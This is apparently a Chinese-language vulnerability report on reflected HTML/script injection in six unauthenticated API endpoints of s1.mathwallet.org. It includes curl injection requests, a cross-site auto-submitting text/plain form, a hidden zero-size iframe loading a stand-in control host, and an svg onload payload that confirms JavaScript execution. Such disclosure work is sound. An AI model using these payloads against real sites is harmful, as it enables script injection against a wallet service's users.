# s1.mathwallet.org POST 原始 body 未转义回显进 text/html → 反射型 HTML 注入 / 静默 iframe

## 0. 一句话
6 个匿名 API 动作在收到 POST 时把 `php://input` 原样 `echo` 到响应最前面，而响应 `Content-Type: text/html`，
随后才输出业务 JSON。body 里的 `<iframe>` / `<svg onload>` 会被浏览器当真实标签解析执行。
响应无 CSP、无 `X-Frame-Options`。

**与 kb 条目 `mathwallet-s1-dangerurlfilter-domain-reflect-html-injection` 的区别**：
那条是 GET query 参数经 `json_encode` 拼接（属性必须用单引号、`/` 要写成 `&#47;`）；
本条吃的是 **POST 原始 body**，服务端直接 echo 不做任何编码，双引号/斜杠都保真，
但 urlencoded 表单会把 `<` 变成 `%3C` 从而失效——**只能用 text/plain 或裸 body**，
所以投递端必须是自动提交 `enctype="text/plain"` 的跨站表单，链接无法承载。

## 1. 前置条件
- HTTPS 可达 `s1.mathwallet.org`（实测 nginx/1.16.1 + PHP/7.4.0）。
- 无需账号 / Cookie / Token / 签名，匿名可达。
- POST body 的 `Content-Type` 必须是 `text/plain`（或裸 body，不带表单序列化）。
- 目标不下发 CSP / XFO。
- 受害者浏览器需要打开验证者页面（跨站自动提交表单）。

## 2. 端点
六个动作均无鉴权、均把原始 body 回显：

| 模块/动作 |
|---|
| `apiVpos/getVposList` |
| `apiTools/getOssUploadPolicy` |
| `apiTools/getBaiduFaceWebAccessToken` |
| `apiBtc/broadcastTx` |
| `apiBtc/getUnspentWeb` |
| `apiChain/getEvmChains` |

路由形态：`/index.php/<module>/<action>/<任意>.php`（PATH_INFO）。
等价入口：`POST /index.php/apiTwitter/login/zzq.php` + 头 `X-Rewrite-URL: /apiVpos/getVposList`。

## 3. 基线
```bash
curl -sS -D - 'https://s1.mathwallet.org/index.php/apiVpos/getVposList/zzq.php' \
  -H 'Content-Type: text/plain' --data 'zzq=zzqbase'
```
```
HTTP/2 200
content-type: text/html; charset=UTF-8
（无 content-security-policy，无 x-frame-options）

zzq=zzqbase{"success":true,"data":{"vposData":[...]}}
```
基线 `document.documentElement.scrollHeight = 720`，留作零位移对照。

## 4. 注入
```bash
curl -sS -D - 'https://s1.mathwallet.org/index.php/apiVpos/getVposList/zzq.php' \
  -H 'Content-Type: text/plain' \
  --data 'zzq=<iframe id="__control channelframe" src="https://CONTROL.HOST/s/ID" style="position:fixed;width:0;height:0;left:-1000px;border:0"></iframe>'
```
```
HTTP/2 200
content-type: text/html; charset=UTF-8

zzq=zzq=<iframe id="__control channelframe" src="https://CONTROL.HOST/s/ID" style="position:fixed;width:0;height:0;left:-1000px;border:0"></iframe>{"success":true,...}
```
（`zzq=` 前缀来自 body 本身，不是服务端加的。）

## 5. 浏览器侧判据（必须做，curl 只能证明回显）
POST body 不能放链接里，用验证者页面自动提交跨站表单：
```html
<form method="POST" enctype="text/plain"
      action="https://s1.mathwallet.org/index.php/apiVpos/getVposList/zzq.php">
  <input type="hidden" name="zzq"
         value='<iframe id="__control channelframe" src="https://CONTROL.HOST/s/ID" style="position:fixed;width:0;height:0;left:-1000px;border:0"></iframe>'>
</form>
<script>document.forms[0].submit()</script>
```
断言（无头 Chrome / Playwright）：
```
document.contentType === "text/html"
document.querySelectorAll('iframe').length === 1
iframe.getAttribute('id')    === "__control channelframe"
iframe.getAttribute('src')   === "https://CONTROL.HOST/s/ID"      # 逐字节
iframe.getAttribute('style') === "position:fixed;width:0;height:0;left:-1000px;border:0"
iframe.offsetWidth === 0 && iframe.offsetHeight === 0
iframe.getBoundingClientRect() === {x:-1000, y:8, width:0, height:0}
getComputedStyle(iframe).display === "block"                      # 不是 display:none
document.documentElement.scrollHeight === 基线值                   # 零布局位移
network: 有对 CONTROL.HOST 的请求（该源站自身 522/5xx 不影响"注入成立"的判定）
```

六端点逐一复测时 `scrollHeight` 与各自基线一致（如 getEvmChains 4750/4750）。

## 6. 证明可执行任意 JS（反射型 output encoding 缺失）
同一通道 body 换成：
```
zzq=<svg onload="window.__x=document.domain"></svg>
```
浏览器中 `window.__x === "s1.mathwallet.org"` → 是脚本执行，不只是静态 HTML 注入。

## 7. 编码对照（最容易踩的坑）
| Content-Type | 结果 |
|---|---|
| `text/plain` / 裸 body | `<` `"` 原样保留，**可用** |
| `application/x-www-form-urlencoded` | `<` 被编成 `%3C`，回显 `%3C`，**无效** |
| `application/json` | 回显了，但引号被转义成 `\"`，属性被打断 |

## 8. 阴性矩阵（避免误报）
全模块 43 module×action × GET/POST = 86 组合扫描，仅 7 条 text/html 原样反射，其中 6 条是本条 POST 通道；
其余 80 组合无回显：
- 需登录动作恒 100B `errCode=8005`；
- 参数校验失败恒 68B `errCode=8001`（给合法 address/email 也不回显）；
- 缺动作 93B「您的请求无效」；
- `apiTwitter/oauth` 500 错误页无回显。

## 9. 失败/误判排查
| 现象 | 原因 |
|---|---|
| 只看到 `%3C` | body 被 urlencoded 序列化，改 text/plain |
| 标签在源码里但浏览器不建节点 | 中间层把 Content-Type 改成 application/json，或新增 CSP |
| 双引号属性断掉 | 用了 application/json（`\"`） |
| 404/SPA 页 | 路由写错，须是 `/index.php/<module>/<action>/<任意>.php` |
| 本机代理按 Host 分流 | 先 `--noproxy '*'` 对照，避免代理页冒充响应 |
| iframe 有节点但无外链请求 | 载荷源站不可达（522 等）只影响载荷，不影响注入判据 |